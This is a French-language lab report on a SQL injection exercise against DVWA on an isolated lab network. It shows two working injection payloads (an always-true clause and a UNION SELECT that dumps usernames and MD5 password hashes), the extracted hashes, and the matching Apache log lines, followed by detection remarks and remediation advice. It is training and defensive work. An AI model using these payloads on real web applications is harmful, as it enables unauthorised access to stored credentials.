# Rapport d'attaque — SQL Injection (DVWA)

**Projet :** NetStrike — Jour 3
**Date :** 02/12/2026
**Cible :** `NetStrike-Target` (192.168.56.20), DVWA — module *SQL Injection*
**Niveau de sécurité DVWA :** Low
**Outils :** Firefox (Kali), inspection manuelle, `tail -f` sur les logs Apache

---

## 1. Objectif

Démontrer qu'un champ de saisie non filtré (`User ID`) permet de modifier la requête SQL exécutée par l'application, et d'en extraire des données non prévues par l'interface.

## 2. Contexte

DVWA a été installé sur `NetStrike-Target` (Apache 2.4.66, PHP 8.5.4, MariaDB), isolée sur le segment virtuel `netstrike-lab` avec `NetStrike-Kali` (192.168.56.10). Aucune des deux machines n'a accès à Internet ni au réseau de l'hôte pendant les tests.

Rescan Nmap avant l'attaque (comparé au jour 2) :

| Port | Service | Jour 2 | Jour 3 |
|------|---------|--------|--------|
| 22/tcp | OpenSSH 10.2p1 | Ouvert | Ouvert |
| 80/tcp | Apache httpd 2.4.66 | — | **Ouvert (nouveau)** |

L'installation de DVWA a donc ajouté une nouvelle surface d'attaque (port 80), sans modifier le reste du système.

## 3. Preuve n°1 — Contournement logique de l'authentification

**Requête envoyée (champ User ID) :**
```
%' or '0'='0
```

**Résultat observé :** la page affiche les 5 comptes de la table `users` (admin, Gordon Brown, Hack Me, Pablo Picasso, Bob Smith), alors que le champ ne devait retourner qu'un seul utilisateur.

**Explication technique.** La requête côté serveur est construite ainsi (sans requête préparée) :
```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id';
```
L'entrée utilisateur devient :
```sql
SELECT first_name, last_name FROM users WHERE user_id = '%' or '0'='0';
```
La clause `'0'='0'` est toujours vraie, donc la condition `WHERE` devient vraie pour chaque ligne de la table.

## 4. Preuve n°2 — Extraction de données arbitraires (UNION SELECT)

**Requête envoyée :**
```
%' UNION SELECT user, password FROM users -- -
```

**Résultat observé :** les 5 lignes s'affichent à nouveau, mais la colonne « Surname » montre cette fois un hash MD5 au lieu d'un nom de famille :

| Utilisateur | Hash (colonne détournée) |
|---|---|
| admin | `5f4dcc3b5aa765d61d8327deb882cf99` |
| gordonb | `e99a18c428cb38d5f260853678922e03` |
| 1337 | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| pablo | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| smithy | `5f4dcc3b5aa765d61d8327deb882cf99` |

**Observation importante :** `admin` et `smithy` partagent **exactement le même hash**. Cela signifie qu'ils utilisent le même mot de passe en clair (`password`), et révèle l'absence de « sel » (*salt*) dans le stockage des mots de passe : deux mots de passe identiques produisent toujours le même hash, ce qui facilite une attaque par table précalculée (*rainbow table*).

**Explication technique.** `UNION SELECT` permet de concaténer les résultats d'une seconde requête arbitraire à ceux de la requête d'origine, tant que le nombre de colonnes correspond. Ici, on a demandé `user, password` à la place de `first_name, last_name` : l'application affiche loyalement ce que la base lui a renvoyé, sans vérifier que ce sont bien les colonnes attendues.

## 5. Corrélation avec les journaux (`/var/log/apache2/access.log`)

Chaque requête d'injection a été observée en direct dans le journal Apache de la cible :

```
192.168.56.10 - - [02/Dec/2026:14:25:30 +0000] "GET /dvwa/vulnerabilities/sqli/?id=%25%27+or+%270%27%3D%270&Submit=Submit HTTP/1.1" 200 1867 ...
192.168.56.10 - - [02/Dec/2026:14:27:56 +0000] "GET /dvwa/vulnerabilities/sqli/?id=%25%27+UNION+SELECT+user%2C+password+FROM+users+--+-&Submit=Submit HTTP/1.1" 200 2004 ...
```

**Point clé pour la défense :** Apache renvoie un code `200 OK` identique à celui d'une requête légitime. Le serveur web ne fait aucune distinction entre une requête normale et une injection : seule l'application (le code PHP) peut — et doit — filtrer l'entrée. Un système de détection basé uniquement sur les codes HTTP ne verrait rien d'anormal ici ; il faudrait inspecter le contenu du paramètre `id` (présence de `UNION`, `'`, `OR`, etc.) pour repérer l'attaque.

## 6. Recommandations

1. **Requêtes préparées** (PDO ou mysqli avec paramètres liés) au lieu de concaténer l'entrée utilisateur dans la requête SQL.
2. **Validation stricte de l'entrée** : si `User ID` est censé être numérique, rejeter tout caractère non numérique avant d'atteindre la base.
3. **Hashage avec sel** (bcrypt, argon2) au lieu de MD5 brut, pour que deux mots de passe identiques ne produisent jamais le même hash.
4. **Principe du moindre privilège** : le compte MySQL utilisé par l'application ne devrait avoir accès qu'aux colonnes/tables réellement nécessaires, pas à l'ensemble de la base.

## 7. Conclusion

Ce test confirme que l'absence de filtrage d'entrée permet à la fois un contournement logique (afficher des données non autorisées) et une extraction ciblée (lire une colonne arbitraire, ici les hashs de mots de passe). L'attaque est invisible au niveau du serveur web (codes HTTP normaux) et ne peut être détectée qu'en inspectant le contenu des requêtes applicatives.
